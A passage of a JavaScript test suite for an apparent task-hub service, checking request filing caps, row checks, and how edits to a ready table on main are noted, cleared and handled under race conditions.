  const rows = (k) => Array.from({ length: 40 }, (_, i) => `| X${i} | job ${i}${k} | g | D | ready |`).join('\n')
  const md = (k) => `| # | Job | Goal | Decided | State |\n|---|---|---|---|---|\n${rows(k)}\n`
  const mains = { demo: { readyText: md('') } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  // 30 at once, while main is slow to read: never more than 30 filed
  let release; mains.demo.gate = new Promise((r) => { release = r })
  const all = Array.from({ length: 35 }, (_, i) => h.call('POST', '/projects/demo/requests', a, { row: `X${i}` }))
  await new Promise((r) => setTimeout(r, 50)); delete mains.demo.gate; release()
  const got = (await Promise.all(all)).map((x) => x.status)
  assert.equal(got.filter((x) => x === 201).length, 30); assert.equal(got.filter((x) => x === 429).length, 5)
  // the cap full, a row check that would replace the words: 429, nothing replaced
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  mains.demo.readyText = md(' edited')
  const rc = await h.call('POST', '/projects/demo/requests/1/row-check', a)
  assert.equal(rc.status, 429)
  assert.equal((await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request.state, 'working')
})

test('S1e review 3: a row check asks the board to wait a little (10 s at most) for a fetch; a filing does not', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [], sawRead: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  assert.deepEqual(mains.demo.sawRead, [null, { waitFetchMs: 10_000 }])
})

test('S1e review 5: an edited row never withdraws a request whose session has run — the owner is told on it, once', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  const c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/row-check', a)).body.go, true) // its session starts
  await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'blocked', words: 'Pushed; the check is red.', stop: { for: 'runner', why: 'other' } })
  mains.demo.readyText = READY_MD('**The runner, edited**')
  const n = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(n.status, 200); assert.equal(n.body.did, 'noted')
  const r = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(r.state, 'blocked'); assert.match(r.updates.at(-1).words, /edited on main since this session ran; the open branch or pull request was built on the old words/)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409) // told once
  // handed back and claimed again: the row check goes on with the old words, noting the edit (once)
  const rf = await h.call('POST', '/projects/demo/requests/1/refile', OWNER, { words: 'go on' }); assert.equal(rf.status, 200, JSON.stringify(rf.body))
  const cl = await h.call('POST', '/projects/demo/requests/1/claim', a); assert.equal(cl.status, 200, JSON.stringify(cl.body))
  mains.demo.readyText = READY_MD('**The runner, edited twice**')
  const rc = await h.call('POST', '/projects/demo/requests/1/row-check', a); assert.equal(rc.status, 200, JSON.stringify(rc.body))
  assert.equal(rc.body.go, true); assert.equal(rc.body.noted, true)
  assert.equal((await h.call('GET', '/projects/demo/requests', OWNER)).body.requests.length, 1) // nothing withdrawn, nothing new
})

test('S1e review 6 (pK): a started request stopped on a question, its row then edited, is still sent back when the question closes', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  let c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/row-check', a)).body.go, true)
  await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'blocked', words: 'red', stop: { for: 'runner', why: 'other' } })
  await h.call('POST', '/projects/demo/requests/1/refile', OWNER, { words: 'again' })
  mains.demo.questions = [{ id: 'Q5', state: 'open' }]; mains.demo.readyText = READY_MD('**The runner**, needs Q5')
  c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  const rc = await h.call('POST', '/projects/demo/requests/1/row-check', a)
  assert.equal(rc.body.did, 'waiting'); assert.equal(rc.body.noted, true); assert.deepEqual(rc.body.request.waitsOn, ['Q5'])
  mains.demo.questions = []
  const back = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(back.status, 200); assert.equal(back.body.did, 'refiled')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409)
  // the same in fileRow's own path: not yet noted, stopped on Q6 by the hub, then edited and Q6 opened/closed
  mains.demo.questions = [{ id: 'Q6', state: 'open' }]; mains.demo.readyText = READY_MD('**The runner**, needs Q5 and Q6')
  c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/row-check', a)).body.did, 'waiting')
  mains.demo.questions = [{ id: 'Q7', state: 'open' }]; mains.demo.readyText = READY_MD('**The runner**, needs Q7 now')
  const re = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' }) // new words, new question: noted and re-marked
  assert.equal(re.status, 200); assert.deepEqual(re.body.request.waitsOn, ['Q7']); assert.equal(re.body.request.editedOnMain, re.body.request.editedOnMain)
  mains.demo.questions = []
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'refiled')
  assert.equal((await h.call('GET', '/projects/demo/requests', OWNER)).body.requests.length, 1)
})

test('S1e review 6 (pL): a row edited while its request is being built, ready or shipping is noted on it — once for each new set of words', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  const c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  mains.demo.readyText = READY_MD('**The runner, but do it differently**')
  const w = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(w.status, 200); assert.equal(w.body.did, 'noted'); assert.equal(w.body.request.state, 'working')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409) // once
  await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'ready', words: 'PR #9', commit: 'a'.repeat(40) })
  mains.demo.readyText = READY_MD('**The runner, differently again**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted') // new words: noted again
  assert.equal((await h.call('POST', '/projects/demo/requests/1/ship', OWNER, {})).status, 200)
  mains.demo.readyText = READY_MD('**The runner, a third way**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted') // shipping too
  const r = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(r.updates.filter((u) => /edited on main/.test(u.words)).length, 3)
})

test('S1e review 7: a row edited back to the words its request was built on clears the edit note\'s mark', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  mains.demo.readyText = READY_MD('**The runner, differently**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted')
  mains.demo.readyText = READY_MD() // back to the words it was built on
  const back = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(back.status, 200); assert.equal(back.body.did, 'unedited'); assert.equal(back.body.request.editedOnMain, null)
  assert.match(back.body.request.updates.at(-1).words, /back to the words it was built on/)
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409)
})

test('S1e final check (pQ): a stale read never clears an edit mark a newer read set — the clearing reads main afresh first', async (t) => {
  const mains = { demo: { readyText: READY_MD('**A**'), questions: [], sawRead: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  let open; mains.demo.gate = new Promise((r) => { open = r }); mains.demo.once = true
  const stale = h.call('POST', '/projects/demo/requests', a, { row: 'R5' }) // its read began on main A
  await new Promise((r) => setTimeout(r, 50))
  mains.demo.readyText = READY_MD('**B**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted')
  open()
  const s = await stale
  assert.equal(s.status, 409)
  const r = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(typeof r.editedOnMain, 'string')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409)
  assert.equal((await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request.updates.filter((u) => /edited on main/.test(u.words)).length, 1)
  assert.ok(mains.demo.sawRead.some((o) => o && o.waitFetchMs > 0)) // the clearing asked for a fresh read
})

test('S1e final check 2 (pR): a row edited back is read afresh before any 409 — a hub read behind main does not keep the mark', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  mains.demo.readyText = READY_MD('**B**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted')
  mains.demo.staleText = READY_MD('**B**'); mains.demo.readyText = READY_MD() // main has it back; the hub's last fetch has not
  const back = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(back.status, 200); assert.equal(back.body.did, 'unedited'); assert.equal(back.body.request.editedOnMain, null)
})

test('S1e final check 2: a row check never clears a mark set while it read main', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a) // started
  let open; mains.demo.gate = new Promise((r) => { open = r }); mains.demo.once = true
  const rc = h.call('POST', '/projects/demo/requests/1/row-check', a) // its read began on the old words
  await new Promise((r) => setTimeout(r, 50))
  mains.demo.readyText = READY_MD('**B**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted')
  open(); await rc
  assert.equal(typeof (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request.editedOnMain, 'string')
})

test('S1e final check: a row check that finds the edit answers the request as it now is', async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' }).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  const c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'blocked', words: 'red', stop: { for: 'runner', why: 'other' } })
  await h.call('POST', '/projects/demo/requests/1/refile', OWNER, { words: 'again' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  mains.demo.readyText = READY_MD('**The runner, edited**')
  const rc = await h.call('POST', '/projects/demo/requests/1/row-check', a)
  assert.equal(rc.body.go, true); assert.equal(rc.body.noted, true); assert.equal(typeof rc.body.request.editedOnMain, 'string')
})
